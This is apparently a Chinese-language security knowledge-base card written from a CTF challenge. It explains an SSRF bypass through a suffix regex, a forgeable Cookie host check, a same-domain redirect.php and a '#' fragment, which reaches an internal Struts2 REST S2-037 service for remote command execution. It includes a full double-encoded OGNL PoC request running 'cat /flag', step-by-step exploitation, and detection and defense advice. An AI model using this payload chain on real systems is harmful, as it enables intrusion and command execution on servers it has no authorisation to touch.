---
id: web-generic-ssrf-redirect-param-fragment-suffix-regex-loopback-struts2
title: '图片后缀正则 + 可控 Cookie 主机校验被同域 redirect.php 参数与 # fragment 绕过：curl FOLLOWLOCATION 打内网 Struts2 REST（S2-037）RCE 并借 base64 img 回显'
type: scenario
domain: web
path: web/generic/ssrf
technique: ssrf-redirect-param-fragment-suffix-cookie-check-struts2-loopback
tags:
- ssrf
- web
- php
- curl
- redirect
- suffix-bypass
- fragment
- struts2
- s2-037
- loopback
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: verifier-V1308
  verified_at: '2026-12-15T20:57:39+08:00'
  notes: '已对照原文与图35-41核对：Cookie HOST 自证校验（is_cat 的 substr 与后缀正则）、redirect.php 拼 .php 被 # fragment 吞、curl FOLLOWLOCATION 打 127.0.0.1:8080 Struts2 REST、S2-037/CVE-2016-4438、data:image base64 回显解码；未复跑。'
url: /docs/web/generic/ssrf/web-generic-ssrf-redirect-param-fragment-suffix-regex-loopback-struts2/
draft: false
kb_aliases:
- redirect.php?u= SSRF 绕过
- 后缀正则绕过
- Cookie HOST 校验无效
- curl FOLLOWLOCATION 内网 Struts2
- data:image base64 回显解码
- is_cat 正则绕过
---

## 一句话结论

商品页 `market.php?url=` 对用户 URL 做两道字符串校验：`is_cat()` 的正则要求 URL 以 jpg/png/gif 结尾，并要求 `substr($url,7,28)`（https 为 8）等于 `$_COOKIE['HOST']`——后者是攻击者可控的 Cookie，等于无效。攻击者把同域 `redirect.php?u=<内网 URL>` 塞进 url：外层字符串满足正则（域名合法、末尾是 `#x.jpg`），redirect.php 又把 `Location` 设为 `u.".php"`，追加的 `.php` 落在 `#` fragment 后被忽略；market.php 的 curl 开启 FOLLOWLOCATION 跟随跳到 `http://127.0.0.1:8080/struts2-rest-showcase/orders/3/<S2-037 OGNL payload>?...&command=cat /flag&#x.jpg.php` 打内网 Struts2 REST 执行命令，响应被 base64 编进 `<img src="data:image/jpeg;base64,...">`，解码即得 flag。

## 原理

- **校验（function.php `is_cat($url)`）**：
  - `$condition_1 = preg_match("/^(https?):\/\/[a-zA-Z0-9]+[_\-]?[a-zA-Z0-9]+\.[a-zA-Z0-9]+[_-]?[a-zA-Z0-9]+\.[a-zA-Z0-9]{2,}([\/?].*)?\.(jpg|png|gif)$/i", $url);` —— 要求以 `.jpg|png|gif` 结尾，中间允许 `([\/?].*)?` 任意段；
  - `$condition_2 = (substr($url,7,28)==$_COOKIE['HOST'] || substr($url,8,28)==$_COOKIE['HOST']);` —— 比对的基准来自客户端 Cookie `HOST`。
- **条件 2 是空壳**：`$_COOKIE['HOST']` 由请求方自带（该站业务本身也要求 Cookie HOST=站点域名），攻击者随手把它设成 url 第 7/8 位起的 28 个字符即可令条件 2 恒真；真正生效的只有条件 1 的后缀正则。
- **入口与抓取（market.php）**：取 `$_REQUEST['url']`，is_cat 通过后 `$image = "data:image/jpeg;base64,".base64_encode(@curl($url));`；`curl()` 里 `CURLOPT_FOLLOWLOCATION => 1`、SSL 校验关闭。
- **绕过布局**：`url = https://<允许域>/redirect.php?u=<内网URL>%26%23x.jpg`
  - 外层主机是允许域的合法域名（过正则的主机部分，`[a-zA-Z0-9]` + 三段式域名，具体 host 需与其形制相符），末尾 `#x.jpg` 让 `\.(jpg|png|gif)$` 匹配；`#` 在正则里只是普通字符，不影响匹配。
  - 第一跳由 curl 打到同域 `redirect.php?u=...`；`redirect.php`：`header("Location: ".$_GET['u'].".php");`（u 后强拼 `.php`）。
  - 把 `#`（URL 里编码为 `%23`）放在 u 的最后：拼接后成为 `...#x.jpg.php`，`#` 起即 fragment 不发给内网服务器，顺带“消化”强拼的 `.php`。
  - curl 跟随 Location 到 `http://127.0.0.1:8080/...` —— SSRF 进入内网；内网响应原样成为 curl 返回值。
- **内网目标与 RCE**：8080 跑 `struts2-rest-showcase`（Tomcat），S2-037（CVE-2016-4438，Struts2 REST 插件）可用。把 OGNL 表达式放在 `orders/3/<...>` 路径（`...` 双重编码），以 `(#_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)?(...):xx.toString.json?obj=com.opensymphony.xwork2.dispatcher.HttpServletResponse&content=233&command=cat /flag` 形式：`#wr=#context[#parameters.obj[0]].getWriter()` 取得响应输出，`@java.lang.Runtime@getRuntime().exec(#parameters.command[0]).getInputStream()` 执行命令并写回响应。
- **回显解码**：market.php 把内网响应 base64 后放进 img 的 data URI；从页面源码抠出 base64 解码即 flag（原文在终端 `echo '<base64>' | base64 -d` 得到 `flag{...}`）。
- **端口探测**：同一个 url 参数可先扫内网端口（Intruder 扫 8000-8080，8080 响应长度 2350 与其它 2150 不同）；base64 解码该响应看到 “Here is the secret place of deep web … hint: /struts2-rest-showcase/orders.xhtml”。
- **为什么成立**：安全决策全在“初始 URL 的字符串形态”（后缀正则、可被客户端 Cookie 伪造的主机前缀），curl 跟随重定向时对新目标（甚至内网回环）不做任何复核；fragment 让攻击者能在满足后缀正则的同时藏掉强制追加的 `.php`。

## 触发条件

- 服务端有用户可控 URL 的抓取/预览接口，用 curl 且开启 FOLLOWLOCATION。
- URL 校验为字符串级（图片后缀正则 + 主机名子串或客户端可控 Cookie 对照），不校验最终跳转目标。
- 同域内有能拼出 `Location: <用户参数>.php` 的重定向端点（参数可指定任意 URL/内网地址）。
- 内网存在可打的服务（本例 Struts2 REST S2-037 / CVE-2016-4438）或可借盲探测端口。
- 响应有回显通道（此处 base64 data URI）。

## 利用步骤

1. 下载并审计源码包（站底 `/source_code_version_1.tgz`）：确认 `is_cat` 正则与 Cookie HOST 条件、`curl()` 的 FOLLOWLOCATION、`redirect.php` 的 `Location: $_GET['u'].".php"`。
2. 设 Cookie `HOST` 与 URL 前 28 字符匹配（或与站点域名一致）；用合法图片 URL 走一次正常流程。
3. 端口探测：构造 `redirect.php?u=http%3A//127.0.0.1%3A<port>/` 枚举 8000-8100，比对 img base64 解出的响应长度，发现 8080；解码 8080 响应看到提示 `orders.xhtml`。
4. 组装 S2-037 的 u：`http://127.0.0.1:8080/struts2-rest-showcase/orders/3/<OGNL payload>` + `?&obj=com.opensymphony.xwork2.dispatcher.HttpServletResponse&content=233&command=cat /flag` + ``&#x.jpg``，对 u 逐层 URL 编码后放进 `redirect.php?u=`。
5. GET `/market.php?url=https%3A//<host>/redirect.php%3Fu%3D<...>%26%23x.jpg`，取出响应页面 `<img src="data:image/jpeg;base64,...">`，base64 解码得 flag。

## PoC

```http
GET /market.php?url=https%3A//<ALLOWED_HOST>/redirect.php%3Fu%3Dhttp%253A//127.0.0.1%253A8080/struts2-rest-showcase/orders/3/%2528%252523_memberAccess%253d%2540ognl.OgnlContext%2540DEFAULT_MEMBER_ACCESS%2529%253F%2528%252523wr%253d%252523context%255B%252523parameters.obj%255B0%255D%255D.getWriter%2528%2529%252C%252523rs%253d%2540org.apache.commons.io.IOUtils%2540toString%2528%2540java.lang.Runtime%2540getRuntime%2528%2529.%252565%252578%252565%252563%2528%252523parameters.command%255B0%255D%2529.getInputStream%2528%2529%2529%2529%253Axx.toString.json%253F%2526obj%253Dcom.opensymphony.xwork2.dispatcher.HttpServletResponse%2526content%253D233%2526command%253Dcat%252520/flag%2526%2523x.jpg HTTP/1.1
Host: <ALLOWED_HOST>:8006
Cookie: PHPSESSID=<sess>; HOST=<ALLOWED_HOST>
```

要点：内层 u 里的 `#` 写 `%23`、结尾 `x.jpg` 供外层正则 `\.jpg$` 匹配；外层 `redirect.php` 追加的 `.php` 被 `#` fragment 吞掉。

## 变体与关联

- 重定向绕过 URL 后缀/协议白名单的通用场景见 [[web-generic-ssrf-curl-redirect-protocol-surface-suffix-whitelist-bypass]]（第一跳 URL 过校验、302 跳到 dict/gopher，校验只看原 URL）；本卡是「同域 redirect 参数拼接 + `#` fragment 吞 `.php` + 双重编码 OGNL 进内网执行」的完整 SSRF 链。
- Struts2 REST S2-037 的 OGNL 细节见 [[web-java-framework-struts2-s2-033-s2-037-rest-dmi-ognl-rce]]。
- “基于客户端 Cookie 的校验等于没有校验”的核验思路（此处 HOST cookie 既用于业务又用于 substr 比较）。
- data:image base64 回显 + 端口响应长度差可作盲 SSRF 内网探测与回显解码的通用手法。
- 若 redirect 参数被限制同域，则需找其它 open redirect 或协议绕过（gopher/302 等）。

## 检测与防御

- 抓取接口对 URL 解析后做严格 host 白名单（服务端配置），禁止内网/回环/元数据地址；禁用 FOLLOWLOCATION 或逐跳复核目标。
- 不要用客户端 Cookie/头做安全比对基准（HOST 应由服务端确定）；对 `redirect.php` 一类跳转 endpoint 固定目标或白名单参数，别把用户输入拼进 Location。
- 检测：url 参数含 `redirect.php?u=` 且 u 指向 127.0.0.1/内网 IP、`%23` 隐藏后缀、双重编码的 OGNL 关键字（`_memberAccess`、`OgnlContext`、`Runtime@getRuntime`）；curl 进程访问 127.0.0.1 高位的陌生端口；响应 data:image base64 解出 HTML/命令输出。
